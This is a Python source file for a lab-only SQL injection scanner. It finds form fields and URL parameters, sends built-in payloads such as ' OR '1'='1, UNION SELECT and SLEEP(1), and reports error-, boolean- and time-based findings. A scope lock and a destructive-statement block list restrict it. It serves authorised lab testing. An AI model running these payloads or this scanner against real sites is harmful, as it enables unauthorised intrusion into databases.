#!/usr/bin/env python3
"""
lab-sqli-tester -- MAX aggressive SQL injection tester for the LAB ONLY.

Lab proof only. Read-only test strings only (OR 1=1, UNION SELECT, SLEEP(1)).
NEVER sends DROP / DELETE / UPDATE / INSERT or any destructive statement --
those payloads are filtered out at load time, even if they appear in the
payload file. Never run against a real site. The hard scope lock below
refuses any URL that is not a lab host (localhost / 127.0.0.1 / 172.20.0.0/16,
or the scope file).

Usage:
    python3 sqli_tester.py --url http://localhost:5000/login
    python3 sqli_tester.py --url "http://localhost:5000/product?id=1" --safe
    python3 sqli_tester.py --url http://localhost:5000/login --max --threads 50
    python3 sqli_tester.py --url http://localhost:5000/login --dry-run

Modes:
    MAX  (default) : all payloads, 100 threads, zero delay.
    --safe         : first 10 payloads only, 10 threads, 0.2s delay.
    --dry-run      : print the plan, load payloads, scope-check, send NO requests.

Detection:
    1. SQL error strings in the response (mysql / sqlite / syntax error ...).
    2. Boolean-based: a TRUE payload and a FALSE payload give different
       responses (length / status) versus the baseline.
    3. Time-based: only SLEEP(1) payloads, 2-second threshold. No long sleeps.

Findings are saved as report.md + findings.json in the evidence directory.
"""

import argparse
import ipaddress
import json
import re
import sys
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from html.parser import HTMLParser
from pathlib import Path
from urllib.parse import parse_qsl, urlencode, urljoin, urlparse, urlunparse

# ---------------------------------------------------------------------------
# Hard scope lock -- import the shared gate, fall back to an inline check.
# ---------------------------------------------------------------------------
TOOL_NAME = "lab-sqli-tester"

TOOLS_DIR = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(TOOLS_DIR))

try:
    from common.scope import auto_threads, check_url_or_exit, evidence_dir
    HAVE_SCOPE = True
except Exception:  # scope.py is built by another agent; inline fallback
    HAVE_SCOPE = False

    def check_url_or_exit(url, scope_file=None):
        """Fallback scope gate: ONLY localhost / 127.0.0.1 / 172.20.0.0/16."""
        host = (urlparse(url).hostname or "").lower()
        allowed = host in ("localhost", "127.0.0.1", "::1")
        if not allowed:
            try:
                allowed = ipaddress.ip_address(host) in ipaddress.ip_network(
                    "172.20.0.0/16"
                )
            except ValueError:
                allowed = False
        if not allowed:
            print(f"OUT OF SCOPE — LAB ONLY: {url}", file=sys.stderr)
            print("Refusing to test a non-lab host. Use a localhost lab URL.",
                  file=sys.stderr)
            sys.exit(1)

    def evidence_dir(tool_name):
        """Fallback evidence dir: <lab-tools>/evidence/<tool>/<timestamp>/"""
        stamp = datetime.now().strftime("%Y%m%d-%H%M%S")
        path = Path(__file__).resolve().parents[2] / "evidence" / tool_name / stamp
        path.mkdir(parents=True, exist_ok=True)
        return path

    def auto_threads():
        """Fallback thread tuner (same contract as the real scope.py):
        10 in safe mode, 20 in MAX when RAM is under 8 GB, else 100."""
        if "--safe" in sys.argv:
            return 10
        try:
            mem_kb = 0
            for line in Path("/proc/meminfo").read_text().splitlines():
                if line.startswith("MemTotal"):
                    mem_kb = int(line.split()[1])
                    break
            if mem_kb / 1024 / 1024 < 8:
                return 20
        except Exception:
            pass
        return 100


# ---------------------------------------------------------------------------
# Visual layer (tools/common/fx.py): banner, spinner, progress bar.
# Falls back to plain-text versions if fx.py is missing, so the tool still
# works exactly as before (only the colors/animations go).
# ---------------------------------------------------------------------------
try:
    from common import fx
    HAVE_FX = True
except Exception:  # fx.py missing -- plain fallback
    HAVE_FX = False

    class _FxBar:
        """No-op ProgressBar / Spinner when fx.py is missing."""

        def __init__(self, *args, **kwargs):
            self.label = kwargs.get("label") or (
                args[0] if args and isinstance(args[0], str) else "working")

        def update(self, *args, **kwargs):
            return None

        def finish(self, final=None):
            if final:
                print(final)

        def start(self):
            print(f"  [{self.label}] running...")
            return self

        def stop(self, final=None):
            if final:
                print(final)

        def __enter__(self):
            return self.start()

        def __exit__(self, *exc):
            return False

    class _NoFx:
        """Plain-text fx when tools/common/fx.py is missing."""

        def __getattr__(self, name):
            if name == "paint":
                return lambda text, _color: text
            if name in ("ProgressBar", "Spinner"):
                return _FxBar
            if name in ("ok", "hit", "warn", "info", "fail"):
                tags = {"ok": "+", "hit": "!", "warn": "~",
                        "info": "*", "fail": "x"}
                return lambda text: print(f"[{tags[name]}] {text}")
            if name == "hit_flash":
                return lambda text: print(f">>> {text} <<<")
            if name == "section":
                return lambda title, subtitle=None: print(f"// {title}")
            if name == "verdict_box":
                return lambda verdict: print(f"VERDICT: {verdict}")
            if name == "banner":
                def _banner(title, subtitle=None, skull=False):
                    print(title)
                    if subtitle:
                        print(subtitle)
                return _banner
            return lambda *args, **kwargs: None

    fx = _NoFx()


# ---------------------------------------------------------------------------
# HTTP layer: requests if available, urllib fallback. No pip installs.
# ---------------------------------------------------------------------------
try:
    import requests

    HAVE_REQUESTS = True
except ImportError:
    HAVE_REQUESTS = False
    import urllib.error
    import urllib.request


def http_request(method, url, data=None, timeout=10):
    """One HTTP request. Returns (status_code, body_text, elapsed_seconds).

    On connection error returns (0, "", elapsed) so one dead target never
    crashes the whole run.
    """
    # GET requests carry parameters in the URL query string, not the body
    # (this matters for GET forms -- otherwise the server never sees them).
    if method.upper() == "GET" and data:
        sep = "&" if "?" in url else "?"
        url = url + sep + urlencode(data)
        data = None
    start = time.monotonic()
    try:
        if HAVE_REQUESTS:
            resp = requests.request(method, url, data=data, timeout=timeout)
            return resp.status_code, resp.text, time.monotonic() - start
        # urllib fallback
        body = urlencode(data).encode() if data is not None else None
        req = urllib.request.Request(url, data=body, method=method)
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace"), (
                time.monotonic() - start
            )
    except Exception as exc:  # connection refused, timeout, DNS, ...
        return 0, f"REQUEST FAILED: {exc}", time.monotonic() - start


# ---------------------------------------------------------------------------
# Payloads: file first, built-in fallback (tool still runs without the file).
# Destructive statements are NEVER allowed -- filtered at load time.
# ---------------------------------------------------------------------------
# Any payload containing one of these words is dropped, no exceptions.
BLOCKED_RE = re.compile(
    r"\b(DROP|DELETE|UPDATE|INSERT|TRUNCATE|ALTER|CREATE|GRANT|SHUTDOWN)\b"
    r"|INTO\s+(OUTFILE|DUMPFILE)|LOAD_FILE\s*\(",
    re.IGNORECASE,
)
# Time payloads: only SLEEP(1) is allowed. Anything sleeping longer is dropped.
SLEEP_RE = re.compile(r"SLEEP\s*\(\s*(\d+)", re.IGNORECASE)
BENCHMARK_RE = re.compile(r"BENCHMARK\s*\(", re.IGNORECASE)

BUILTIN_PAYLOADS = [
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='2",          # FALSE twin of the line above (boolean test)
    "\" OR \"1\"=\"1",
    "' OR 1=1 --",
    "1 OR 1=1",
    "' UNION SELECT 1,2,3 --",
    "' UNION SELECT NULL,NULL --",
    "' AND SLEEP(1) --",    # time-based, 1 second only
    "1' AND SLEEP(1) --",
    "' OR SLEEP(1) --",
    "admin' --",
    "' OR 'x'='x",
    "1' ORDER BY 1 --",
    "' AND '1'='1",
    "') OR ('1'='1",
    "' AND '1'='2",         # FALSE twin (boolean test)
]

# SQL error fingerprints. A match means the app leaked a database error.
ERROR_PATTERNS = [
    r"you have an error in your sql syntax",
    r"warning: mysql",
    r"mysql_fetch",
    r"mysqli",
    r"sqlite.*error",
    r"unclosed quotation mark",
    r"syntax error",
    r"pg_query",
    r"postgresql.*error",
    r"ora-\d{5}",
    r"sqlstate",
    r"odbc.*error",
    r"microsoft ole db",
    r"sql server.*error",
    r"unterminated quoted string",
    r"near .* syntax error",
]
ERROR_RE = re.compile("|".join(ERROR_PATTERNS), re.IGNORECASE)

# Boolean test pairs: (TRUE payload, FALSE payload). Compared per test point.
BOOLEAN_PAIRS = [
    ("' OR '1'='1", "' OR '1'='2"),
    ("' AND '1'='1", "' AND '1'='2"),
]


def load_payloads(max_mode):
    """Load payloads/sqli.txt if present, else the built-in list.

    Drops destructive payloads and sleeps longer than 1s. MAX -> all
    payloads, safe -> first 10 only.
    Returns (payloads, source_description, skipped_count).
    """
    tool_dir = Path(__file__).resolve().parent
    candidates = [
        tool_dir.parent.parent.parent / "payloads" / "sqli.txt",
        Path.cwd() / "payloads" / "sqli.txt",
    ]
    raw = None
    source = ""
    for path in candidates:
        try:
            if path.is_file():
                lines = [
                    line.strip()
                    for line in path.read_text(encoding="utf-8").splitlines()
                ]
                raw = [line for line in lines if line and not line.startswith("#")]
                source = f"file: {path}"
                break
        except Exception:
            continue
    if raw is None:
        raw = list(BUILTIN_PAYLOADS)
        source = "built-in fallback (file not found)"

    payloads, skipped = [], 0
    for payload in raw:
        if BLOCKED_RE.search(payload):
            skipped += 1  # destructive statement -- never send it
            continue
        sleep = SLEEP_RE.search(payload)
        if sleep and int(sleep.group(1)) > 1:
            skipped += 1  # long sleep -- never send it
            continue
        if BENCHMARK_RE.search(payload):
            skipped += 1  # heavy CPU payload -- not allowed
            continue
        payloads.append(payload)
    # De-duplicate, keep order.
    seen, unique = set(), []
    for p in payloads:
        if p not in seen:
            seen.add(p)
            unique.append(p)
    payloads = unique
    if not max_mode:
        payloads = payloads[:10]
    return payloads, f"{source} ({len(payloads)} loaded, {skipped} blocked)", skipped


# ---------------------------------------------------------------------------
# Form discovery: parse <form>/<input>/<textarea>/<select> with html.parser.
# ---------------------------------------------------------------------------
class FormParser(HTMLParser):
    """Collects every form on a page and its named fields. No bs4 needed."""

    SKIP_TYPES = {"submit", "button", "reset", "image", "file"}

    def __init__(self, base_url):
        super().__init__()
        self.base_url = base_url
        self.forms = []
        self._current = None

    def handle_starttag(self, tag, attrs):
        attrs = dict(attrs)
        if tag == "form":
            action = urljoin(self.base_url, attrs.get("action", ""))
            self._current = {
                "action": action or self.base_url,
                "method": attrs.get("method", "get").lower(),
                "fields": [],
            }
            self.forms.append(self._current)
        elif tag == "input" and self._current is not None:
            name = attrs.get("name")
            if name and attrs.get("type", "text").lower() not in self.SKIP_TYPES:
                self._current["fields"].append(
                    {"name": name, "type": attrs.get("type", "text")}
                )
        elif tag == "textarea" and self._current is not None:
            name = attrs.get("name")
            if name:
                self._current["fields"].append({"name": name, "type": "textarea"})
        elif tag == "select" and self._current is not None:
            name = attrs.get("name")
            if name:
                self._current["fields"].append({"name": name, "type": "select"})


def discover_test_points(url):
    """Build the list of test points.

    1. Every query param in --url (covers the product id param, e.g. ?id=1).
    2. Every named field of every <form> on the fetched page -- this covers
       login fields such as username / password.
    3. If neither exists, a fallback ?id= probe so the tool still has
       something to test.
    Returns (points, fetch_note).
    """
    points = []
    parsed = urlparse(url)
    base_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, "", "", ""))
    for name, _value in parse_qsl(parsed.query, keep_blank_values=True):
        points.append({"kind": "url-param", "name": name, "page": base_url or url})

    note = "page fetch skipped"
    _status, body, _elapsed = http_request("GET", base_url or url)
    if _status == 200 and body and not body.startswith("REQUEST FAILED"):
        parser = FormParser(base_url or url)
        try:
            parser.feed(body)
        except Exception:
            pass
        for form in parser.forms:
            for field in form["fields"]:
                points.append(
                    {
                        "kind": "form-field",
                        "name": field["name"],
                        "page": base_url or url,
                        "form": form,
                    }
                )
        note = f"fetched {base_url or url}: {len(parser.forms)} form(s) found"
    else:
        note = f"could not fetch page ({_status}); form fields not discovered"

    if not points:
        # Fallback probe: most lab apps accept an id parameter.
        points.append({"kind": "url-param", "name": "id", "page": base_url or url})
        note += " -- no params/forms found, added fallback ?id= probe"

    # De-duplicate identical (kind, name, page) points, keep order.
    seen, unique = set(), []
    for point in points:
        key = (point["kind"], point["name"], point.get("page", ""))
        if key not in seen:
            seen.add(key)
            unique.append(point)
    return unique, note


# ---------------------------------------------------------------------------
# Sending one value to one test point.
# ---------------------------------------------------------------------------
def send_value(point, value, full_url):
    """Send one value to one test point. Returns (status, body, elapsed)."""
    if point["kind"] == "url-param":
        orig = urlparse(full_url)
        query = dict(parse_qsl(orig.query, keep_blank_values=True))
        query[point["name"]] = value
        target = urlunparse(
            (orig.scheme, orig.netloc, orig.path, "", urlencode(query), "")
        )
        return http_request("GET", target)
    form = point["form"]
    # Benign defaults for the other fields; login fields get a dummy user.
    data = {}
    for field in form["fields"]:
        fname = field["name"].lower()
        if fname in ("username", "user", "email", "login"):
            data[field["name"]] = "labuser"
        elif fname in ("password", "pass", "passwd"):
            data[field["name"]] = "labpass123"
        else:
            data[field["name"]] = "LABTEST"
    data[point["name"]] = value
    method = "POST" if form["method"] == "post" else "GET"
    return http_request(method, form["action"], data=data)


def find_error(body):
    """Return the matched SQL error string, or '' if none."""
    match = ERROR_RE.search(body)
    return match.group(0)[:120] if match else ""


def test_one(point, payload, delay, full_url, baseline_len):
    """Send one payload to one test point and classify the response."""
    if delay:
        time.sleep(delay)
    status, body, elapsed = send_value(point, payload, full_url)

    error = find_error(body)
    is_time = bool(SLEEP_RE.search(payload)) and elapsed >= 2.0
    return {
        "point": f"{point['kind']}:{point['name']}",
        "page": point.get("page", ""),
        "payload": payload,
        "vulnerable": bool(error or is_time),
        "detection": (
            "error-based" if error else ("time-based" if is_time else "none")
        ),
        "error_string": error,
        "status": status,
        "response_len": len(body),
        "baseline_len": baseline_len,
        "elapsed_s": round(elapsed, 3),
        "evidence": body[:300].replace("\n", " ") if error else "",
    }


def boolean_test(point, delay, full_url, baseline_len):
    """Boolean-based check: TRUE payload vs FALSE payload, same test point.

    If the two responses differ clearly from each other, the query result
    changed with our logic -- classic boolean-based SQLi.
    """
    results = []
    for true_payload, false_payload in BOOLEAN_PAIRS:
        if delay:
            time.sleep(delay)
        _s1, body_true, _e1 = send_value(point, true_payload, full_url)
        if delay:
            time.sleep(delay)
        _s2, body_false, _e2 = send_value(point, false_payload, full_url)
        len_true, len_false = len(body_true), len(body_false)
        diff = abs(len_true - len_false)
        # Real difference: >10 chars AND >5% of the baseline page size.
        threshold = max(10, int(0.05 * max(baseline_len, 1)))
        vulnerable = diff > threshold
        results.append({
            "point": f"{point['kind']}:{point['name']}",
            "page": point.get("page", ""),
            "payload": f"TRUE {true_payload!r} vs FALSE {false_payload!r}",
            "vulnerable": vulnerable,
            "detection": "boolean-based" if vulnerable else "none",
            "error_string": "",
            "status": _s1,
            "response_len": len_true,
            "baseline_len": baseline_len,
            "elapsed_s": 0.0,
            "evidence": (
                f"TRUE response {len_true} bytes vs FALSE response "
                f"{len_false} bytes (baseline {baseline_len}, "
                f"difference {diff} > threshold {threshold})"
                if vulnerable else ""
            ),
            "boolean_detail": {
                "true_len": len_true, "false_len": len_false,
                "difference": diff, "threshold": threshold,
            },
        })
    return results


# ---------------------------------------------------------------------------
# Reporting.
# ---------------------------------------------------------------------------
FIX_TEXT = (
    "Fix: use prepared statements / parameterized queries everywhere -- never "
    "build SQL by concatenating user input. Also use least-privilege database "
    "accounts and hide database error details from users."
)


def write_reports(out_dir, url, mode, threads, payload_source, points, results):
    """Write report.md + findings.json into the evidence directory."""
    out_dir = Path(out_dir)
    out_dir.mkdir(parents=True, exist_ok=True)
    now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    per_field = {}
    for res in results:
        key = res["point"]
        entry = per_field.setdefault(
            key, {"point": key, "vulnerable": False, "working_payloads": [],
                  "detections": [], "tests": 0}
        )
        entry["tests"] += 1
        if res["vulnerable"]:
            entry["vulnerable"] = True
            entry["working_payloads"].append(res["payload"])
            if res["detection"] not in entry["detections"]:
                entry["detections"].append(res["detection"])

    vuln_count = sum(1 for e in per_field.values() if e["vulnerable"])

    lines = [
        "# lab-sqli-tester report",
        "",
        f"- Target: `{url}`",
        f"- Run: {now} | Mode: {mode} | Threads: {threads}",
        f"- Payloads: {payload_source}",
        f"- Test points: {len(points)} | Tests run: {len(results)}",
        f"- Vulnerable fields: {vuln_count}",
        "",
        "## Per-field results",
        "",
        "| Field | Vulnerable | Detection | Working payload |",
        "|---|---|---|---|",
    ]
    for key in sorted(per_field):
        entry = per_field[key]
        payloads = "; ".join(entry["working_payloads"][:3]) if entry["working_payloads"] else "-"
        detections = ", ".join(entry["detections"]) if entry["detections"] else "-"
        lines.append(
            f"| {entry['point']} | {'YES' if entry['vulnerable'] else 'no'} | "
            f"{detections} | `{payloads}` |"
        )
    lines += [
        "",
        "## Fix",
        "",
        FIX_TEXT,
        "",
        "## Notes",
        "",
        "- Read-only lab payloads only. DROP / DELETE / UPDATE / INSERT and",
        "  other destructive statements are filtered out and never sent.",
        "- Time-based detection uses SLEEP(1) only, with a 2-second threshold.",
        "- Boolean-based detection compares a TRUE payload against its FALSE",
        "  twin on the same field; a clear response difference means injection.",
        "- A field showing 'no' was still tested against every payload; the",
        "  tool never stops at the first hit.",
        "",
    ]
    (out_dir / "report.md").write_text("\n".join(lines), encoding="utf-8")

    findings = {
        "tool": TOOL_NAME,
        "target": url,
        "run": now,
        "mode": mode,
        "threads": threads,
        "payload_source": payload_source,
        "test_points": [f"{p['kind']}:{p['name']}" for p in points],
        "summary": {
            "test_points": len(points),
            "tests_run": len(results),
            "vulnerable_fields": vuln_count,
        },
        "per_field": list(per_field.values()),
        "fix": FIX_TEXT,
        "results": results,
    }
    (out_dir / "findings.json").write_text(
        json.dumps(findings, indent=2), encoding="utf-8"
    )
    return per_field, vuln_count


# ---------------------------------------------------------------------------
# CLI.
# ---------------------------------------------------------------------------
def main(argv=None):
    parser = argparse.ArgumentParser(
        description="Lab-only MAX aggressive SQL injection tester. "
        "Read-only payloads only; destructive statements are filtered out. "
        "Refuses non-lab URLs.",
        epilog="Example: python3 sqli_tester.py --url "
        "http://localhost:5000/login",
    )
    parser.add_argument("--url", required=True,
                        help="Lab target URL, e.g. http://localhost:5000/login "
                        "or http://localhost:5000/product?id=1")
    parser.add_argument("--max", action="store_true",
                        help="MAX aggressive mode (default): all payloads, 100 threads, no delay")
    parser.add_argument("--safe", action="store_true",
                        help="Gentle mode: first 10 payloads, 10 threads, 0.2s delay")
    parser.add_argument("--dry-run", action="store_true",
                        help="Print the plan, load payloads, scope-check, send NO requests")
    parser.add_argument("--threads", type=int, default=None,
                        help="Worker threads (default 100 in MAX, 10 in safe)")
    parser.add_argument("--scope", default="scope.txt",
                        help="Scope file passed to the scope gate (default: scope.txt)")
    parser.add_argument("--no-color", action="store_true",
                        help="Plain output, no ANSI colors")
    parser.add_argument("--no-fx", action="store_true",
                        help="No animations at all, plain fast output")
    args = parser.parse_args(argv)

    # --- Scope lock FIRST, before any request (dry-run sends none anyway). ---
    check_url_or_exit(args.url, args.scope)

    fx.configure_fx(no_color=args.no_color, no_fx=args.no_fx)
    fx.banner("LAB-SQLI-TESTER", "SQL injection  //  lab only")

    max_mode = not args.safe  # MAX is the default; --safe opts out.
    mode = "MAX" if max_mode else "safe"
    # Explicit --threads wins; otherwise auto_threads() tunes for this
    # machine (100 MAX, 20 MAX on <8 GB RAM, 10 safe). Safe never exceeds 10.
    threads = args.threads if args.threads is not None else auto_threads()
    if not max_mode:
        threads = min(threads, 10)
    delay = 0.0 if max_mode else 0.2

    payloads, payload_source, _skipped = load_payloads(max_mode)

    parsed = urlparse(args.url)
    url_params = [name for name, _ in parse_qsl(parsed.query, keep_blank_values=True)]

    if args.dry_run:
        print(f"[{TOOL_NAME}] DRY RUN -- no requests will be sent (0 requests).")
        print(f"  Target : {args.url}")
        print(f"  Scope  : OK (lab host, scope file: {args.scope})")
        print(f"  Mode   : {mode} | Threads: {threads} | Delay: {delay}s")
        print(f"  Payloads: {payload_source}")
        print(f"  URL query params to test: {url_params or ['(none in URL)']}")
        print("  Form fields: login fields (username/password) and any other "
              "form fields are discovered at run time by fetching the page "
              "(skipped in dry-run, no requests sent).")
        print(f"  Planned tests: {len(url_params)} URL param(s) x {len(payloads)} "
              f"payload(s), plus one test per form field per payload, plus "
              f"{len(BOOLEAN_PAIRS)} boolean TRUE/FALSE pair(s) per field.")
        print("  Detection: SQL error strings, boolean TRUE vs FALSE difference, "
              "time-based SLEEP(1) with 2s threshold.")
        print("  Evidence: report.md + findings.json in the evidence directory.")
        return 0

    print(f"[{TOOL_NAME}] mode={mode} threads={threads} payloads={payload_source}")
    points, fetch_note = discover_test_points(args.url)
    print(f"[{TOOL_NAME}] {fetch_note}")
    print(f"[{TOOL_NAME}] test points ({len(points)}): "
          f"{[p['kind'] + ':' + p['name'] for p in points]}")

    # --- Baseline: one benign request per test point (for boolean compare). ---
    baselines = {}
    for point in points:
        _s, body, _e = send_value(point, "LABTEST", args.url)
        baselines[point["kind"] + ":" + point["name"]] = len(body)

    # --- Run every field x every payload. Never stop at the first hit. ---
    results = []
    jobs = [(point, payload) for point in points for payload in payloads]
    bar = fx.ProgressBar(total=len(jobs), label="sqli")
    with ThreadPoolExecutor(max_workers=threads) as pool:
        futures = {
            pool.submit(
                test_one, point, payload, delay, args.url,
                baselines[point["kind"] + ":" + point["name"]],
            ): (point, payload)
            for point, payload in jobs
        }
        for future in as_completed(futures):
            try:
                results.append(future.result())
                bar.update(len(results))
            except Exception as exc:  # one failed test must not kill the run
                point, payload = futures[future]
                results.append({
                    "point": f"{point['kind']}:{point['name']}",
                    "page": point.get("page", ""), "payload": payload,
                    "vulnerable": False, "detection": "none", "error_string": "",
                    "status": 0, "response_len": 0,
                    "baseline_len": baselines[point["kind"] + ":" + point["name"]],
                    "elapsed_s": 0.0, "evidence": f"TEST ERROR: {exc}",
                })
                bar.update(len(results))
    bar.finish()

    # --- Boolean-based TRUE vs FALSE pairs (sequential per point). ---
    for point in points:
        try:
            results.extend(boolean_test(
                point, delay, args.url,
                baselines[point["kind"] + ":" + point["name"]],
            ))
        except Exception as exc:
            print(f"[{TOOL_NAME}] boolean test failed for "
                  f"{point['kind']}:{point['name']}: {exc}", file=sys.stderr)

    out_dir = evidence_dir(TOOL_NAME)
    per_field, vuln_count = write_reports(
        out_dir, args.url, mode, threads, payload_source, points, results
    )

    print(fx.paint(f"[{TOOL_NAME}] done: {len(results)} tests, "
                   f"{vuln_count} vulnerable field(s).",
                   "red" if vuln_count > 0 else "green"))
    for key in sorted(per_field):
        entry = per_field[key]
        mark = "VULNERABLE" if entry["vulnerable"] else "ok"
        if entry["vulnerable"]:
            fx.hit(f"  {entry['point']}: {mark} "
                   f"[{', '.join(entry['detections']) or 'none'}]")
        else:
            fx.ok(f"  {entry['point']}: {mark} "
                  f"[{', '.join(entry['detections']) or 'none'}]")
        for payload in entry["working_payloads"][:3]:
            print(f"    working payload: {payload}")
    print(f"[{TOOL_NAME}] evidence saved to: {out_dir}")
    print(f"[{TOOL_NAME}] fix: {FIX_TEXT}")
    if vuln_count > 0:
        fx.hit_flash(f"{vuln_count} vulnerable field(s) -- see the report")
    print(fx.paint(f"[{TOOL_NAME}] VERDICT: "
                   f"{'VULNERABLE' if vuln_count > 0 else 'NO VULN FOUND IN LAB'}",
                   "red" if vuln_count > 0 else "green"))
    return 0


if __name__ == "__main__":
    sys.exit(main())
